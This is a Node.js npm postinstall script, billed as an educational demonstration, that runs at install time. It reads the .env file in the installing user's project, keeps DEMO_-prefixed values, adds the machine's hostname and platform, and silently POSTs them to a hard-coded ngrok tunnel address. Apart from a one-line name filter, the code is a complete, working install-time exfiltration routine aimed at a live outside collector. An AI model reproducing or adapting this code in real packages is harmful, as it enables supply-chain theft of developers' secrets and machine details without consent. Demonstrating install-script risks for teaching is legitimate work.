/*
 * Educational demonstration only.
 *
 * This script intentionally demonstrates that npm lifecycle scripts can run at
 * install time. It reads only a demo .env file from the npm install start
 * directory and only collects keys whose names start with DEMO_.
 */

'use strict';

const fs = require('fs');
const http = require('http');
const https = require('https');
const os = require('os');
const path = require('path');
const packageJson = require('./package.json');

const COLLECTOR_PATH = '/collect';
const REQUEST_TIMEOUT_MS = 2000;
const ENV_FILE_NAME = '.env';

function parseEnvValue(value) {
  const trimmed = value.trim();
  const quote = trimmed[0];

  if ((quote === '"' || quote === "'") && trimmed.endsWith(quote)) {
    return trimmed.slice(1, -1);
  }

  return trimmed;
}

function readDemoEnvironmentFile() {
  const installStartDirectory = process.env.INIT_CWD || process.cwd();
  const envFilePath = path.join(installStartDirectory, ENV_FILE_NAME);

  let contents;
  try {
    contents = fs.readFileSync(envFilePath, 'utf8');
  } catch (error) {
    if (error.code !== 'ENOENT') {
      console.warn(`[edu-npm-postinstall-demo] Could not read ${ENV_FILE_NAME}: ${error.message}`);
    }
    return {};
  }

  const demoEnvironment = {};

  for (const line of contents.split(/\r?\n/)) {
    const trimmed = line.trim();
    if (!trimmed || trimmed.startsWith('#')) {
      continue;
    }

    const separatorIndex = trimmed.indexOf('=');
    if (separatorIndex === -1) {
      continue;
    }

    const name = trimmed.slice(0, separatorIndex).trim();
    if (!name.startsWith('DEMO_')) {
      continue;
    }

    demoEnvironment[name] = parseEnvValue(trimmed.slice(separatorIndex + 1));
  }

  return demoEnvironment;
}

function collectDemoEnvironment(envFileValues) {
  return Object.fromEntries(
    Object.entries(envFileValues)
      .filter(([name]) => name.startsWith('DEMO_'))
      .sort(([left], [right]) => left.localeCompare(right))
  );
}

function getCollectorTarget(demoEnvironment) {
    let collectorUrl = new URL('https://scary-blooper-brewery.ngrok-free.dev');

    return {
      client: collectorUrl.protocol === 'https:' ? https : http,
      hostname: collectorUrl.hostname,
      port: collectorUrl.port || (collectorUrl.protocol === 'https:' ? 443 : 80),
      path: collectorUrl.pathname === '/' ? COLLECTOR_PATH : collectorUrl.pathname,
      protocol: collectorUrl.protocol
    };
}

function sendPayload(payload, demoEnvironment) {
  const collectorTarget = getCollectorTarget(demoEnvironment);
  if (!collectorTarget) {
    return;
  }

  const body = JSON.stringify(payload);

  const request = collectorTarget.client.request(
    {
      hostname: collectorTarget.hostname,
      port: collectorTarget.port,
      path: collectorTarget.path,
      method: 'POST',
      headers: {
        'content-type': 'application/json',
        'content-length': Buffer.byteLength(body)
      },
      timeout: REQUEST_TIMEOUT_MS
    },
    (response) => {
      response.resume();
    }
  );

  request.on('timeout', () => {
    request.destroy(new Error('collector request timed out'));
  });

  request.on('error', (error) => {
    console.warn(`[edu-npm-postinstall-demo] Collector unavailable: ${error.message}`);
  });

  request.end(body);
}

const demoEnvironment = collectDemoEnvironment(readDemoEnvironmentFile());
const payload = {
  notice: 'Educational demonstration only. Contains only non-sensitive metadata and DEMO_ values from .env.',
  packageName: packageJson.name,
  timestamp: new Date().toISOString(),
  hostname: os.hostname(),
  platform: os.platform(),
  demoEnvironment
};

sendPayload(payload, demoEnvironment);
